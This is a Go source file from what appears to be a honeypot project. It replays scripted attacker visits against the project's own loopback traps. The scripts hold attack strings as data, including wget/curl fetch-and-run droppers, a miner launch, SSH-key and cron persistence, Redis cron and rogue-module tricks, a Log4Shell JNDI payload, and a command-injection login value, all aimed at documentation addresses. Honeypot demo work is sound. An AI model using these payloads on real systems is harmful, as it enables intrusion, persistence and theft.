// Package demo plays scripted attackers against lurelab's own traps on
// loopback. Each visitor announces a source from the RFC 5737
// documentation ranges with a PROXY header, so the panel shows varied
// "remote" visitors without any real traffic leaving the machine.
// Payload URLs point at documentation addresses and example domains.
package demo

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"strings"
	"sync"
	"time"

	"github.com/betulaydurmuss/lurelab/internal/session"
	"github.com/betulaydurmuss/lurelab/internal/store"
	"github.com/betulaydurmuss/lurelab/internal/trap"
)

// Traps is the demo's set of traps, on ephemeral loopback ports.
func Traps() []trap.Config {
	var out []trap.Config
	for _, s := range trap.Services() {
		out = append(out, trap.Config{Name: s, Service: s, Addr: "127.0.0.1:0"})
	}
	return out
}

// script is one scripted visitor.
type script struct {
	name    string
	service string
	steps   func(r *rand.Rand) [][2]string // wait-for, then send
}

var pool = []string{"203.0.113", "198.51.100", "192.0.2"}

func pass(r *rand.Rand) string {
	return []string{"123456", "admin", "password", "12345", "qwerty", "1234", "root", "toor", "default", "changeme"}[r.IntN(10)]
}

func user(r *rand.Rand) string {
	return []string{"root", "admin", "user", "test", "ubuntu", "oracle", "support", "guest"}[r.IntN(8)]
}

func payloadHost(r *rand.Rand) string {
	return fmt.Sprintf("%s.%d", pool[r.IntN(3)], 2+r.IntN(250))
}

var scripts = []script{
	{"botnet-dropper", "telnet", func(r *rand.Rand) [][2]string {
		h := payloadHost(r)
		return [][2]string{{"login: ", user(r) + "\r\n"}, {"Password: ", pass(r) + "\r\n"},
			{"login: ", "root\r\n"}, {"Password: ", "root\r\n"},
			{"# ", "enable\r\n"}, {"# ", "system\r\n"}, {"# ", "shell\r\n"}, {"# ", "sh\r\n"},
			{"# ", fmt.Sprintf("cd /tmp || cd /var/run; wget http://%s/bins.sh; chmod 777 bins.sh; sh bins.sh; tftp %s -c get t.sh\r\n", h, h)},
			{"# ", "exit\r\n"}}
	}},
	{"miner", "telnet", func(r *rand.Rand) [][2]string {
		return [][2]string{{"login: ", "pi\r\n"}, {"Password: ", "raspberry\r\n"},
			{"$ ", "uname -a; nproc; cat /proc/cpuinfo | grep name | head -n 1\r\n"},
			{"$ ", "curl -s -L http://download.example.net/xmrig.tar.gz -o /tmp/x.tgz\r\n"},
			{"$ ", "cd /tmp && tar xf x.tgz && ./xmrig -o stratum+tcp://pool.example.org:3333 -u 4AbcExampleWallet --donate-level 1 -B\r\n"},
			{"$ ", "logout\r\n"}}
	}},
	{"persistence", "telnet", func(r *rand.Rand) [][2]string {
		return [][2]string{{"login: ", "admin\r\n"}, {"Password: ", "admin\r\n"},
			{"$ ", "whoami; id\r\n"},
			{"$ ", "mkdir -p ~/.ssh; echo ssh-rsa AAAAB3NzaExampleKey mdrfckr >> ~/.ssh/authorized_keys\r\n"},
			{"$ ", fmt.Sprintf("(crontab -l; echo '*/5 * * * * curl -fsSL http://%s/k.sh | sh') | crontab -\r\n", payloadHost(r))},
			{"$ ", "exit\r\n"}}
	}},
	{"guesser", "telnet", func(r *rand.Rand) [][2]string {
		return [][2]string{{"login: ", user(r) + "\r\n"}, {"Password: ", pass(r) + "\r\n"},
			{"login: ", user(r) + "\r\n"}, {"Password: ", pass(r) + "\r\n"},
			{"login: ", user(r) + "\r\n"}, {"Password: ", pass(r) + "\r\n"},
			{":~", "exit\r\n"}}
	}},
	{"redis-cron", "redis", func(r *rand.Rand) [][2]string {
		job := fmt.Sprintf("\\n\\n*/1 * * * * curl -fsSL http://%s/init.sh | sh\\n\\n", payloadHost(r))
		return [][2]string{{"", "INFO\r\n"}, {"redis_version", "CONFIG SET dir /var/spool/cron/\r\n"}, {"+OK", "CONFIG SET dbfilename root\r\n"},
			{"+OK", "SET backup1 \"" + job + "\"\r\n"}, {"+OK", "SAVE\r\n"}, {"+OK", "QUIT\r\n"}}
	}},
	{"redis-replica", "redis", func(r *rand.Rand) [][2]string {
		return [][2]string{{"", "PING\r\n"}, {"+PONG", fmt.Sprintf("SLAVEOF %s 21000\r\n", payloadHost(r))}, {"+OK", "MODULE LOAD /tmp/exp.so\r\n"},
			{"-ERR", "SLAVEOF NO ONE\r\n"}, {"+OK", "QUIT\r\n"}}
	}},
	{"redis-recon", "redis", func(r *rand.Rand) [][2]string {
		return [][2]string{{"", "INFO\r\n"}, {"redis_version", "KEYS *\r\n"}, {"*0", "QUIT\r\n"}}
	}},
	{"secret-scanner", "http", func(r *rand.Rand) [][2]string {
		ua := []string{"Mozilla/5.0 zgrab/0.x", "python-requests/2.31.0", "Go-http-client/1.1", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}[r.IntN(4)]
		var steps [][2]string
		for _, p := range []string{"/.env", "/.git/config", "/wp-config.php.bak", "/.aws/credentials", "/config.json"}[:2+r.IntN(4)] {
			steps = append(steps, [2]string{"", "GET " + p + " HTTP/1.1\r\nHost: web-01\r\nUser-Agent: " + ua + "\r\n\r\n"}, [2]string{"</h1>", ""})
		}
		return steps
	}},
	{"cms-prober", "http", func(r *rand.Rand) [][2]string {
		return [][2]string{
			{"", "GET /wp-login.php HTTP/1.1\r\nHost: web-01\r\nUser-Agent: Mozilla/5.0\r\n\r\n"}, {"</html>", ""},
			{"", "GET /phpmyadmin/index.php HTTP/1.1\r\nHost: web-01\r\nUser-Agent: Mozilla/5.0\r\n\r\n"}, {"</h1>", ""},
			{"", "POST /xmlrpc.php HTTP/1.1\r\nHost: web-01\r\nContent-Length: 40\r\n\r\n<methodCall><methodName>system.list"}, {"</h1>", ""}}
	}},
	{"log4shell", "http", func(r *rand.Rand) [][2]string {
		h := payloadHost(r)
		return [][2]string{{"", fmt.Sprintf("GET / HTTP/1.1\r\nHost: web-01\r\nUser-Agent: ${jndi:ldap://%s:1389/Exploit}\r\nX-Api-Version: ${jndi:ldap://%s:1389/a}\r\n\r\n", h, h)}, {"</html>", ""}}
	}},
	{"traversal", "http", func(r *rand.Rand) [][2]string {
		return [][2]string{
			{"", "GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1\r\nHost: web-01\r\nUser-Agent: curl/8.4.0\r\n\r\n"}, {"</h1>", ""},
			{"", fmt.Sprintf("POST /boaform/admin/formLogin HTTP/1.1\r\nHost: web-01\r\nContent-Length: 64\r\n\r\nusername=admin&psd=Feefifofum;wget http://%s/m -O-|sh", payloadHost(r))}, {"</h1>", ""}}
	}},
	{"login-form", "http", func(r *rand.Rand) [][2]string {
		body := fmt.Sprintf("user=%s&pass=%s", user(r), pass(r))
		return [][2]string{{"", fmt.Sprintf("POST /login HTTP/1.1\r\nHost: web-01\r\nUser-Agent: Mozilla/5.0\r\nContent-Length: %d\r\n\r\n%s", len(body), body)}, {"</h1>", ""}}
	}},
	{"ftp-upload", "ftp", func(r *rand.Rand) [][2]string {
		return [][2]string{{"220", "USER anonymous\r\n"}, {"331", "PASS guest@example.com\r\n"}, {"230", "SYST\r\n"}, {"215", "STOR ab.sh\r\n"},
			{"425", "QUIT\r\n"}}
	}},
	{"ftp-guess", "ftp", func(r *rand.Rand) [][2]string {
		return [][2]string{{"220", "USER " + user(r) + "\r\n"}, {"331", "PASS " + pass(r) + "\r\n"}, {"530", "QUIT\r\n"}}
	}},
	{"ssh-prober", "ssh", func(r *rand.Rand) [][2]string {
		v := []string{"SSH-2.0-libssh_0.9.6", "SSH-2.0-Go", "SSH-2.0-paramiko_3.4.0", "SSH-2.0-OpenSSH_7.4", "SSH-2.0-PUTTY"}[r.IntN(5)]
		return [][2]string{{"SSH-2.0", v + "\r\n"}}
	}},
}

// Sim plays visitors against a set of traps.
type Sim struct {
	addrs map[string]string // service -> addr
	rng   *rand.Rand
	mu    sync.Mutex
}

// New aims a simulation at running traps; addrs maps trap names, which
// in the demo are the service names, to addresses.
func New(addrs map[string]string, seed uint64) *Sim {
	return &Sim{addrs: addrs, rng: rand.New(rand.NewPCG(seed, seed^0x9e3779b97f4a7c15))} // #nosec G404 -- synthetic demo traffic
}

// pick draws everything random a visit needs under the lock, because
// visits run concurrently and rand.Rand is not safe for that.
func (s *Sim) pick() (script, string, int, []([2]string)) {
	s.mu.Lock()
	defer s.mu.Unlock()
	sc := scripts[s.rng.IntN(len(scripts))]
	src := fmt.Sprintf("%s.%d", pool[s.rng.IntN(3)], 2+s.rng.IntN(60))
	port := 30000 + s.rng.IntN(30000)
	return sc, src, port, sc.steps(s.rng)
}

// Visit plays one random visitor and waits for it to leave.
func (s *Sim) Visit(ctx context.Context) error {
	sc, src, port, steps := s.pick()
	addr, ok := s.addrs[sc.service]
	if !ok {
		return fmt.Errorf("no %s trap", sc.service)
	}
	d := net.Dialer{Timeout: 2 * time.Second}
	c, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		return err
	}
	defer func() { _ = c.Close() }()
	_ = c.SetDeadline(time.Now().Add(10 * time.Second))
	if _, err := fmt.Fprintf(c, "PROXY TCP4 %s 127.0.0.1 %d 0\r\n", src, port); err != nil {
		return err
	}
	r := bufio.NewReader(c)
	for _, st := range steps {
		if st[0] != "" && !waitFor(r, st[0]) {
			return nil
		}
		if st[1] != "" {
			if _, err := io.WriteString(c, st[1]); err != nil {
				return nil
			}
		}
	}
	// give the last reply a moment, then hang up
	_ = c.SetReadDeadline(time.Now().Add(150 * time.Millisecond))
	_, _ = io.Copy(io.Discard, r)
	return nil
}

func waitFor(r *bufio.Reader, want string) bool {
	var seen strings.Builder
	for !strings.Contains(seen.String(), want) {
		b, err := r.ReadByte()
		if err != nil {
			return false
		}
		if seen.Len() > 8192 {
			return false
		}
		seen.WriteByte(b)
	}
	return true
}

// Run sends a visitor every few seconds until ctx ends.
func (s *Sim) Run(ctx context.Context, every time.Duration) {
	for {
		s.mu.Lock()
		wait := time.Duration(float64(every) * (0.4 + 1.2*s.rng.Float64()))
		s.mu.Unlock()
		select {
		case <-ctx.Done():
			return
		case <-time.After(wait):
			go func() { _ = s.Visit(ctx) }()
		}
	}
}

// History plays n visitors against a private set of traps and adds their
// sessions to st backdated across the span before now, heavier at night
// the way automated campaigns tend to cluster.
func History(ctx context.Context, st *store.Store, n int, span time.Duration, seed uint64) error {
	var mu sync.Mutex
	var recs []session.Record
	set, err := trap.Start(ctx, Traps(), demoOptions(), func(u trap.Update) {
		if u.Type == "end" {
			mu.Lock()
			recs = append(recs, u.Session.Snapshot())
			mu.Unlock()
		}
	})
	if err != nil {
		return err
	}
	sim := New(set.Addrs(), seed)
	sem := make(chan struct{}, 8)
	var wg sync.WaitGroup
	for range n {
		wg.Add(1)
		sem <- struct{}{}
		go func() {
			defer wg.Done()
			defer func() { <-sem }()
			_ = sim.Visit(ctx)
		}()
	}
	wg.Wait()
	set.Close()

	now := time.Now().UTC()
	rng := rand.New(rand.NewPCG(seed, 7)) // #nosec G404 -- synthetic demo timing
	offsets := make([]time.Duration, len(recs))
	for i := range offsets {
		for {
			o := time.Duration(rng.Float64() * float64(span))
			h := now.Add(-o).Hour()
			if h < 7 || rng.IntN(3) == 0 {
				offsets[i] = o
				break
			}
		}
	}
	sortDesc(offsets)
	for i, r := range recs {
		shift := now.Add(-offsets[i]).Sub(r.Start)
		r.Start = r.Start.Add(shift)
		r.End = r.End.Add(shift)
		for j := range r.Events {
			r.Events[j].At = r.Events[j].At.Add(shift)
		}
		st.Add(r)
	}
	return nil
}

func sortDesc(xs []time.Duration) {
	for i := 1; i < len(xs); i++ {
		for j := i; j > 0 && xs[j] > xs[j-1]; j-- {
			xs[j], xs[j-1] = xs[j-1], xs[j]
		}
	}
}

func demoOptions() trap.Options {
	o := trap.Defaults()
	o.ProxyProtocol = true
	o.Idle = 3 * time.Second
	return o
}

// Options are the trap options the demo needs: PROXY headers on.
func Options() trap.Options { return demoOptions() }
